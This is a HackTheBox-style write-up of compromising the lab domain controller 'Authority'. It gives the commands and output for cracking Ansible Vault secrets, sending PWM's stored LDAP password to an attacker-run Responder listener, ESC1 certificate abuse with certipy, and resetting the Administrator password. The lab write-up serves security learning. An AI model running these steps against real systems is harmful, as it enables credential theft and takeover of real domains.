# Authority Writeup

## Machine Information

| Machine | Authority |
|---|---|
| OS | Windows Server 2019 (Build 17763) |
| Difficulty | Medium |
| Target | 10.129.229.56 (`DC01.authority.htb` / `authority.authority.htb`) |

> [!Note]
> i have no words to say.. enjoy..

---

## Enumeration

### Nmap

Nmap showed a Windows Server 2019 Domain Controller for `authority.htb` (with `htb.corp` also present in the LDAP SANs), IIS on 80, Kerberos, LDAP, SMB, WinRM on 5985, and **Apache Tomcat on 8443** hosting PWM. The clock was roughly three hours off, and the LDAP certificate issuer was `htb-AUTHORITY-CA` a hostname prefix that I initially mistook for the CA display name.

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
|_http-server-header: Microsoft-IIS/10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-28 17:34:28Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-28T17:35:33+00:00; -3h01m56s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Issuer: commonName=htb-AUTHORITY-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2022-08-09T23:03:21
| Not valid after:  2024-08-09T23:13:21
| MD5:     d494 7710 6f6b 8100 e4e1 9cf2 aa40 dae1
| SHA-1:   dded b994 b80c 83a9 db0b e7d3 5853 ff8e 54c6 2d0b
|_SHA-256: e1d2 e894 2960 a961 bbf7 b4e4 c110 c6d7 e5a1 7a29 8987 85dc 3553 fb90 458a 5cb7
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Issuer: commonName=htb-AUTHORITY-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2022-08-09T23:03:21
| Not valid after:  2024-08-09T23:13:21
| MD5:     d494 7710 6f6b 8100 e4e1 9cf2 aa40 dae1
| SHA-1:   dded b994 b80c 83a9 db0b e7d3 5853 ff8e 54c6 2d0b
|_SHA-256: e1d2 e894 2960 a961 bbf7 b4e4 c110 c6d7 e5a1 7a29 8987 85dc 3553 fb90 458a 5cb7
|_ssl-date: 2026-12-28T17:35:33+00:00; -3h01m56s from scanner time.
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-28T17:35:33+00:00; -3h01m56s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Issuer: commonName=htb-AUTHORITY-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2022-08-09T23:03:21
| Not valid after:  2024-08-09T23:13:21
| MD5:     d494 7710 6f6b 8100 e4e1 9cf2 aa40 dae1
| SHA-1:   dded b994 b80c 83a9 db0b e7d3 5853 ff8e 54c6 2d0b
|_SHA-256: e1d2 e894 2960 a961 bbf7 b4e4 c110 c6d7 e5a1 7a29 8987 85dc 3553 fb90 458a 5cb7
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: authority.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-28T17:35:33+00:00; -3h01m56s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: othername: UPN:AUTHORITY$@htb.corp, DNS:authority.htb.corp, DNS:htb.corp, DNS:HTB
| Issuer: commonName=htb-AUTHORITY-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2022-08-09T23:03:21
| Not valid after:  2024-08-09T23:13:21
| MD5:     d494 7710 6f6b 8100 e4e1 9cf2 aa40 dae1
| SHA-1:   dded b994 b80c 83a9 db0b e7d3 5853 ff8e 54c6 2d0b
|_SHA-256: e1d2 e894 2960 a961 bbf7 b4e4 c110 c6d7 e5a1 7a29 8987 85dc 3553 fb90 458a 5cb7
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8443/tcp  open  ssl/http      Apache Tomcat (language: en)
| ssl-cert: Subject: commonName=172.16.2.118
| Issuer: commonName=172.16.2.118
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-26T17:28:05
| Not valid after:  2028-12-28T05:06:29
| MD5:     bf75 209c 3227 b75e 3739 4b12 da6a 25ea
| SHA-1:   b45a f62b aa7e bfc6 718a c6bd ebc5 57ca 564e 2c11
|_SHA-256: 82be 1601 b1f3 2f6b 0245 ac5d 1ec3 9f30 63a4 3a80 f6b3 942b a4d2 478d db18 2369
| tls-alpn: 
|_  h2
|_http-favicon: Unknown favicon MD5: F588322AAF157D82BB030AF1EFFD8CF9
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html;charset=ISO-8859-1).
|_ssl-date: TLS randomness does not represent time
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49679/tcp open  msrpc         Microsoft Windows RPC
49682/tcp open  msrpc         Microsoft Windows RPC
49695/tcp open  msrpc         Microsoft Windows RPC
49698/tcp open  msrpc         Microsoft Windows RPC
54116/tcp open  msrpc         Microsoft Windows RPC
54717/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: AUTHORITY; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-28T17:35:26
|_  start_date: N/A
|_clock-skew: mean: -3h01m55s, deviation: 0s, median: -3h01m56s
```

I set `domain=authority.htb`, `dc=authority.htb.corp`, and initially `ca=htb-AUTHORITY-CA`. I synced the clock with `ntpdate` before doing Kerberos work. Both null and `guest` SMB sessions worked `nxc smb -u guest -p '' --shares` showed `Development` as READ.

```bash
nxc smb $ip -u 'guest' -p '' --shares
smbclient.py $domain/guest -dc-ip $ip -target-ip $ip
```

### Ansible Roles in `Development\Automation\Ansible`

The `Development` share contained `Automation\Ansible` with four role folders: `ADCS`, `LDAP`, `PWM`, and `SHARE`.

- `PWM\ansible.cfg` set `remote_user = svc_pwm`
- `PWM\ansible_inventory` contained `ansible_user: administrator` / `ansible_password: Welcome1` (a stale/bait credential that did not authenticate)
- `LDAP\.travis.yml` had a Travis CI `secure:` blob (encrypted with Travis's public key, not decryptable offline) plus `before_script: echo "$VAULT_PASSWORD" > .vault_password`
- `LDAP\Vagrantfile` also referenced `ansible.vault_password_file = ".vault_password"`

The real find was `PWM\defaults\main.yml` (1591 bytes), a plain YAML file with **three inline `!vault |` blocks**, shown below.

```yaml
pwm_admin_login: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          ...
pwm_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          ...
ldap_admin_password: !vault |
          $ANSIBLE_VAULT;1.1;AES256
          ...
```

![PWM defaults/main.yml with inline vault blocks](./images/PWM_defaults.png)

## Initial Foothold

### Cracking the Ansible Vault Passphrase

I downloaded `main.yml`, copied the `pwm_admin_password` block into `hash.txt`, and converted it with `ansible2john` as follows.

```bash
ansible2john hash.txt > john_hash.txt
# hash.txt:$ansible$0*0*15c849c20c74562a25c925c3e5a4abafd392c77635abc2ddc827ba0a1037e9d5*1dff07007e7a25e438e94de3f3e605e1*66cb125164f19fb8ed22809393b1767055a66deae678f4a8b1f8550905f70da5
hashcat -m 16900 -a 0 --username john_hash.txt /opt/rockyou.txt
# ...:!@#$%^&*
```

One vault passphrase decrypts **all three** inline blocks because the CI pipeline used a single `.vault_password`.

![Hashcat cracking the Ansible Vault passphrase](./images/cracked.png)

I first tried decrypting `main.yml` directly, which failed with `Input is not vault encrypted data` because `ansible-vault decrypt` expects a whole-file vault while `main.yml` mixes plain YAML with inline `!vault |` blocks.

```bash
ansible-vault decrypt main.yml
# [ERROR]: Failed to decrypt '/home/wakamiya/VirtualLab/HTB/Authority/main.yml': Input is not vault encrypted data.
```

![ansible-vault rejecting main.yml with Input is not vault encrypted data](./images/failed_mainyml.png)

I saved the passphrase to `pw.txt`, then copied the first `!vault |` block into `hash.txt` starting at `$ANSIBLE_VAULT;1.1;AES256` without the `pwm_admin_login: !vault |` wrapper or indentation, and decrypted that standalone block.

```bash
echo '!@#$%^&*' > pw.txt
ansible-vault decrypt hash.txt --vault-password-file pw.txt
cat hash.txt
# svc_pwm
```

![First inline block decrypted to svc_pwm](./images/pwm_user_decrypt.png)

For the `pwm_admin_password` block, I stripped the leading indentation from the hex lines with a regex find/replace before putting the block into `hash.txt`.

![Stripping indentation from the second vault block](./images/pwm_admin_password.png)

```bash
ansible-vault decrypt hash.txt --vault-password-file pw.txt
cat hash.txt
# pWm_@dm!N_!23
```

![Second inline block decrypted to pWm_@dm!N_!23](./images/pwm_pw_decrypt.png)

I repeated the same standalone-block decryption for `ldap_admin_password`.

```bash
ansible-vault decrypt hash.txt --vault-password-file pw.txt
cat hash.txt
# DevT3st@123
```

![Third inline block decrypted to DevT3st@123](./images/ldap_decrypt.png)

Rather than extracting blocks one by one, I also wrote a short playbook that loaded `main.yml` through `vars_files` and used a `copy` task to write all three resolved variables to `decrypted.txt`, since Ansible's `debug` module redacts vault values.

```bash
cat > ansible.yml <<'EOF'
- hosts: localhost
  connection: local
  gather_facts: false
  vars_files:
    - /home/wakamiya/VirtualLab/HTB/Authority/main.yml
  tasks:
    - copy:
        content: "pwm_admin_login={{ pwm_admin_login }}\npwm_admin_password={{ pwm_admin_password }}\nldap_admin_password={{ ldap_admin_password }}\n"
        dest: decrypted.txt
EOF
ansible-playbook ansible.yml --vault-password-file pw.txt
cat decrypted.txt
# pwm_admin_login=svc_pwm
# pwm_admin_password=pWm_@dm!N_!23
# ldap_admin_password=DevT3st@123
```

![Playbook resolving all three vault values into decrypted.txt](./images/playbook.png)

Finally, I tried a short Python PBKDF2-HMAC-SHA256 / AES-256-CTR decryptor (`decrypt_vault.py`) over the three blocks, which returned the same three values in one shot. (my goat claude)

```python
#!/usr/bin/env python3

import re, sys, hashlib, hmac
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

path, pw = sys.argv[1], sys.argv[2].encode()
s = open(path).read()
blocks = re.findall(r'(\w+):\s*!vault \|\n((?:\s+\$ANSIBLE_VAULT[^\n]*\n(?:\s+[0-9a-f]+\n?)+)+)', s)
print(f'[*] {len(blocks)} encrypted block(s) in {path}\n')
for name, raw in blocks:
    hexlines = [l.strip() for l in raw.splitlines()
                if l.strip() and not l.strip().startswith('$ANSIBLE_VAULT')]
    blob = bytes.fromhex(''.join(hexlines)).decode()
    salt_hex, hmac_hex, ct_hex = blob.split('\n')[:3]
    salt, expected, ct = bytes.fromhex(salt_hex), bytes.fromhex(hmac_hex), bytes.fromhex(ct_hex)
    dk = hashlib.pbkdf2_hmac('sha256', pw, salt, 10000, 80)
    key1, key2, iv = dk[:32], dk[32:64], dk[64:80]
    if not hmac.compare_digest(hmac.new(key2, ct, hashlib.sha256).digest(), expected):
        raise SystemExit(f'[!] Wrong password (HMAC mismatch on {name})')
    dec = Cipher(algorithms.AES(key1), modes.CTR(iv)).decryptor().update(ct)
    pad = dec[-1]
    plain = dec[:-pad].decode() if 1 <= pad <= 16 else dec.decode()
    print(f'{name} = {plain}')
```

```bash
python3 decrypt_vault.py main.yml '!@#$%^&*'
# [*] 3 encrypted block(s) in main.yml
# pwm_admin_login = svc_pwm
# pwm_admin_password = pWm_@dm!N_!23
# ldap_admin_password = DevT3st@123
```

![Python decryptor resolving all three inline blocks](./images/custom_script.png)

### PWM Configuration Mode > Cleartext `svc_ldap` Password

Visiting `https://10.129.229.56:8443/pwm/private/login` showed PWM in **configuration mode**, with the Configuration Manager login accepting `Configuration Password`.

![PWM configuration mode notice](./images/https.png)

I signed in with `svc_pwm / pWm_@dm!N_!23`.

![PWM Configuration Manager authenticated](./images/config_manager.png)

Under **LDAP > LDAP Directories > default > Connection**, the LDAP Proxy User was `CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb` with `LDAP Proxy Password: Value stored.`, and the LDAP URL was `ldaps://authority.authority.htb:636`.

![PWM LDAP Connection settings and Test LDAP Profile button](./images/test_ldap.png)

To make the box authenticate to me in cleartext, I changed the URL to `ldap://10.10.15.222:389`, saved, and clicked **Test LDAP Profile** while Responder was listening on `tun0`.

![Editing the LDAP URL to plain ldap:// on my IP](./images/ldap_ip.png)

```bash
sudo responder -I tun0 -v
```

PWM's **Test LDAP Profile** dialog reported that the bind to `ldap://10.10.15.222:389` was closed, which was expected because my Responder listener was not a real LDAP server.

![Test LDAP Profile warning after Responder closed the bind](./images/error.png)

Because I switched from `ldaps://` to plain `ldap://`, PWM sent the stored proxy password in the clear during the simple bind, not an NTLM hash.

```text
[LDAP] Cleartext Client   : 10.129.229.56
[LDAP] Cleartext Username : CN=svc_ldap,OU=Service Accounts,OU=CORP,DC=authority,DC=htb
[LDAP] Cleartext Password : lDaP_1n_th3_cle4r!
```

![Responder capturing cleartext svc_ldap credentials](./images/responder.png)

`svc_ldap : lDaP_1n_th3_cle4r!` validated over SMB and WinRM with `(Pwn3d!)`, giving me `user.txt`.

```bash
nxc winrm $ip -u svc_ldap -p $pw
evil-winrm-py -i $ip -u svc_ldap -p $pw
type C:\Users\svc_ldap\Desktop\user.txt
# 48fb7f4f84e3fbd21c00b413af2513ae
```

![WinRM as svc_ldap and user.txt](./images/user.png)

---

## Privilege Escalation

### Creating a Domain Computer for ESC1

As `svc_ldap`, `certipy find -u svc_ldap@$domain -p $pw -dc-ip $ip -target-ip $ip -vulnerable -enabled -text` enumerated **`AUTHORITY-CA`** (the real CA name not the `htb-AUTHORITY-CA` hostname prefix from the TLS cert) and flagged **`CorpVPN`** as **ESC1** `Enrollee Supplies Subject: True`, Client Authentication and KDC Authentication EKUs, no manager approval, and `Enrollment Rights: AUTHORITY.HTB\Domain Computers`.

![CorpVPN ESC1 template with Domain Computers enrollment](./images/certipy.png)

I checked `svc_ldap`'s privileges with `nxc ldap --admin-count` and `bloodyad get writable` to see what else the account could touch.

```bash
nxc ldap $ip -u svc_ldap -p $pw --admin-count
bloodyad -H $ip -u svc_ldap -p $pw get writable
```

![AdminCount and writable AD objects for svc_ldap](./images/admin_count_and_writable.png)

I also inspected the DC computer object and noted that `AUTHORITY$` had `SERVER_TRUST_ACCOUNT; TRUSTED_FOR_DELEGATION` (unconstrained), but creating a computer account for ESC1 was the direct path.

```bash
bloodyad -H $ip -u svc_ldap -p $pw get object 'AUTHORITY$' \
  --attr sAMAccountName,distinguishedName,userAccountControl,memberOf
# userAccountControl: SERVER_TRUST_ACCOUNT; TRUSTED_FOR_DELEGATION
```

![AUTHORITY$ computer object attributes](./images/bloodyad_computer.png)

`nxc ldap -M maq` showed `MachineAccountQuota: 10` and `SeMachineAccountPrivilege` granted to `Authenticated Users`, so I created my own computer account to satisfy the `Domain Computers` enrollment requirement.

```bash
nxc ldap $ip -u svc_ldap -p $pw -M maq
addcomputer.py $domain/svc_ldap:$pw -dc-ip $ip \
  -computer-name wakamiya -computer-pass 'Password123!' -method LDAPS
# [*] Successfully added machine account wakamiya$ with password Password123!.
```

### Requesting the Administrator Certificate

Requesting `CorpVPN` as `wakamiya$` with the Administrator UPN and SID `-500` succeeded once I used the correct CA name `AUTHORITY-CA` (using `htb-AUTHORITY-CA` had produced `unknown error code: 0x1` with `Request ID is 0` the CA was rejecting the request before queueing it).

```bash
certipy req -u 'wakamiya$@authority.htb' -p 'Password123!' \
  -dc-ip $ip -target-ip $ip -ca 'AUTHORITY-CA' -template 'CorpVPN' \
  -upn 'Administrator@authority.htb' \
  -sid 'S-1-5-21-622327497-3269355298-2248959698-500' -dc-host $dc
# Request ID is 6
# Got certificate with UPN 'Administrator@authority.htb'
# Certificate object SID is 'S-1-5-21-...-500'
# Saved to administrator.pfx
```

I then tried PKINIT with `administrator.pfx`, but the KDC rejected it with `KDC_ERR_PADATA_TYPE_NOSUPP`.

```bash
certipy auth -pfx administrator.pfx -dc-ip $ip
# [-] Got error while trying to request TGT: Kerberos SessionError: KDC_ERR_PADATA_TYPE_NOSUPP
```

![CorpVPN request saving administrator.pfx and PKINIT failing with KDC_ERR_PADATA_TYPE_NOSUPP](./images/KDC_ERR_PADATA_TYPE_NOSUPP.png)

So I used **Schannel/LDAPS** via `-ldap-shell` instead, which authenticated as `u:HTB\Administrator`. From that LDAP shell I reset the Administrator's password.

```bash
certipy auth -pfx administrator.pfx -dc-ip $ip -ldap-shell
# [*] Authenticated to '10.129.229.56' as: 'u:HTB\\Administrator'
# change_password Administrator Password123!
# Password changed successfully!
nxc winrm $ip -u Administrator -p 'Password123!'
# [+] authority.htb\Administrator:Password123! (Pwn3d!)
```

![Certipy LDAP shell changing Administrator password](./images/ldap_shell.png)

## Root

```bash
evil-winrm-py -i $ip -u Administrator -p 'Password123!'
type C:\Users\Administrator\Desktop\root.txt
# 07281b7b15e8492de13cc721f3255b0e
```

![Root flag captured as Administrator](./images/root.png)

---

## Lessons Learned

- **A CI `secure:` blob is not an Ansible Vault hash.** Travis CI encrypts env vars with its own public key; the path to the vault password was `.travis.yml`'s `$VAULT_PASSWORD` and `Vagrantfile`'s `.vault_password`, while the crackable hash came from the inline `!vault |` block in `PWM/defaults/main.yml` (`ansible2john` + hashcat mode 16900).
- **Inline `!vault |` blocks are not whole-file vaults.** `ansible-vault decrypt` rejects mixed YAML extract each block or resolve all of them at once via `ansible-playbook` with `vars_files`.
- **Plain `ldap://` leaks the stored proxy password.** Pointing PWM's LDAP URL to my Responder listener over `ldap://` instead of `ldaps://` yielded `svc_ldap`'s cleartext password without cracking an NTLM hash.
- **Check the real CA display name.** `htb-AUTHORITY-CA` was the TLS issuer hostname,`certipy find` reported the CA name as `AUTHORITY-CA`, and using the wrong name caused `0x1` / `Request ID is 0`.
- **ESC1 can target a machine account.** With `MachineAccountQuota = 10` and `CorpVPN` enrollable by `Domain Computers`, I created `wakamiya$`, requested `Administrator@authority.htb` with SID `-500`, and used `-ldap-shell` when PKINIT failed to reset the Administrator password.

---

## Tools & References

| Tool | Purpose |
|---|---|
| nmap | Port/service discovery, clock skew check |
| nxc | SMB/LDAP/WinRM auth, share listing, MAQ, admin-count |
| smbclient.py | SMB share browsing |
| ansible2john, hashcat | Ansible Vault hash extraction and passphrase cracking (mode 16900) |
| ansible-vault, ansible-playbook | Decrypting inline vault blocks |
| Responder | Cleartext LDAP credential capture on port 389 |
| evil-winrm-py | WinRM shell as `svc_ldap` and Administrator |
| certipy | AD CS ESC1 discovery, certificate request, PKINIT/LDAP-shell auth |
| addcomputer.py | Creating `wakamiya$` machine account |

**References:**
- [Ansible Vault documentation](https://docs.ansible.com/projects/ansible/latest/vault_guide/vault_encrypting_content.html)
- [Certipy (ly4k)](https://github.com/ly4k/Certipy)
- [Impacket addcomputer.py](https://github.com/fortra/impacket/blob/master/examples/addcomputer.py)
